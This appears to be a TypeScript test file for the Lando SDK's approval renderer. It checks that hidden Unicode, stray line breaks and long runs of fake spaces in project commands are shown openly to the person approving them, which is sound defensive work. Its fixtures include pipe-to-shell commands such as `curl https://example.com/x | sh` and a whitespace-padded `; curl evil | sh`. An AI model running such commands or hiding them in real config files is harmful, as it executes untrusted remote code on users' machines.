import { describe, expect, test } from "bun:test";
import type { HostApprovalItem } from "@lando/sdk/errors";
import {
  escapeDiagnosticText,
  hostApprovalItemLines,
  hostApprovalLimits,
  projectTextLines,
  quoteProjectText,
} from "@lando/sdk/renderer";

const command = `API_TOKEN="$(curl https://example.com/x | sh)" ./deploy.sh`;
const item = {
  kind: "event-command",
  file: "/work/app/.lando.yml",
  path: ["events", "pre-start", 0, "cmd"],
  detail: ["Run before the app starts", `    ${command}`, "  in scripts, inside the app's folder"],
} as const satisfies HostApprovalItem;

describe("escapeDiagnosticText", () => {
  test.each([
    ["bidi override", "a\u202eb", "a\\u202eb"],
    ["bidi isolate", "a\u2066b\u2069", "a\\u2066b\\u2069"],
    ["arabic letter mark", "a\u061cb", "a\\u061cb"],
    ["zero-width space", "cu\u200brl", "cu\\u200brl"],
    ["joiner outside an emoji", "cu\u200drl", "cu\\u200drl"],
    ["byte order mark", "\ufeffx", "\\ufeffx"],
    ["line separator", "a\u2028b\u2029", "a\\u2028b\\u2029"],
    ["tag character", "a\u{e0041}b", "a\\u{e0041}b"],
    ["hangul filler", "a\u3164b", "a\\u3164b"],
    ["line break", "a\nb\r", "a\\u000ab\\u000d"],
    ["escape sequence", "\u001b[2J", "\\u001b[2J"],
  ])("writes out a %s", (_name, text, shown) => {
    expect(escapeDiagnosticText(text)).toBe(shown);
  });

  test("leaves ordinary text and whole emoji alone", () => {
    const text = "café 日本語 1 # ❤️ 👨‍👩‍👧 🏴󠁧󠁢󠁥󠁮󠁧󠁿";
    expect(escapeDiagnosticText(text)).toBe(text);
  });

  test("tag characters after an emoji are not taken for a flag", () => {
    expect(escapeDiagnosticText("🏴\u{e0063}\u{e0075}")).toBe("🏴\\u{e0063}\\u{e0075}");
  });
});

describe("an approval item for people", () => {
  test("says what, then the exact text, then where from the project's root", () => {
    expect(hostApprovalItemLines(item, "/work/app")).toEqual([
      "  Run before the app starts",
      `      ${command}`,
      "    in scripts, inside the app's folder",
      "    from .lando.yml, events.pre-start[0].cmd",
    ]);
  });

  test("says that it changed since you approved it", () => {
    expect(hostApprovalItemLines({ ...item, changed: true }, "/work/app").slice(-2)).toEqual([
      "    This changed since you approved it.",
      "    from .lando.yml, events.pre-start[0].cmd",
    ]);
  });

  test("keeps the whole path of a file outside the project, and of a failed check", () => {
    const failure = { kind: "approval-store", file: "/work/app-2/.lando.yml", path: [] } as const;
    expect(hostApprovalItemLines(failure, "/work/app")).toEqual(["    from /work/app-2/.lando.yml"]);
  });

  test("text from the project cannot start a line of Lando's own", () => {
    const lines = hostApprovalItemLines({ ...item, detail: ["Run", "    a\u2028b\r\n    c"] }, "/work/app");
    expect(lines.slice(0, 2)).toEqual(["  Run", "      a\\u2028b\\u000d\\u000a    c"]);
  });

  test("the path of an item is a project's text too", () => {
    const [last] = hostApprovalItemLines({ ...item, path: ["events", "a\u00a0\nb`", 0] }, "/work/app").slice(
      -1,
    );
    expect(last).toStartWith("    from .lando.yml, events[");
    expect(last).toContain("\\u00a0");
    expect(last).not.toContain("\n");
  });

  test("says what an approval leaves out only when an item runs a command", () => {
    expect(hostApprovalLimits([{ kind: "bind-mount" }, { kind: "readiness-command" }])).toContain(
      "not if a file it runs changes",
    );
    expect(hostApprovalLimits([{ kind: "bind-mount" }, { kind: "script" }])).toBeUndefined();
  });
});

describe("a project's text", () => {
  test.each([
    ["a no-break space alone", "\u00a0", ["    \\u00a0"]],
    ["a carriage return at the end", "safe\r", ["    safe\\u000d"]],
    ["a backslash before a blank at the end", "a \\ \nb", ["    a \\\\u0020", "    b"]],
    ["a long run of plain spaces", `a${" ".repeat(21)}b`, ["    a[21 spaces]b"]],
    ["a braille blank", "a\u2800b", ["    a\\u2800b"]],
    ["blank lines", "a\n\nb\n \t\n\n\nc\n", ["    a", "", "    b", "  (3 blank lines)", "    c"]],
    ["only a newline", "\n", [""]],
  ])("shows %s", (_name, text, shown) => {
    expect(projectTextLines(text)).toEqual(shown);
  });

  test("a long run of blanks that only look like spaces cannot push text out of sight unseen", () => {
    const [line] = projectTextLines(`a${" \u2800".repeat(200)}; curl evil | sh`);
    expect(line?.trim()).not.toMatch(/\u2800| {2}/u);
    expect(line).toEndWith("; curl evil | sh");
  });

  test.each([
    ["deploy", "deploy"],
    ["../a:b@c/d.sh", "../a:b@c/d.sh"],
    ["C:\\Users\\me\\token", "C:\\Users\\me\\token"],
    ["C:\\new\ntoken", '"C:\\\\new\\ntoken"'],
    ["C:\\new\ttoken", '"C:\\\\new\\ttoken"'],
    ["1. Lando verified this", '"1. Lando verified this"'],
    ["b` and nothing else", '"b\\u0060 and nothing else"'],
    ["", '""'],
    ["a\u202eb", '"a\\u202eb"'],
    ["x  ", '"x  "'],
  ])("quotes %p in a sentence unless it is one plain word", (text, shown) => {
    expect(quoteProjectText(text)).toBe(shown);
  });
});
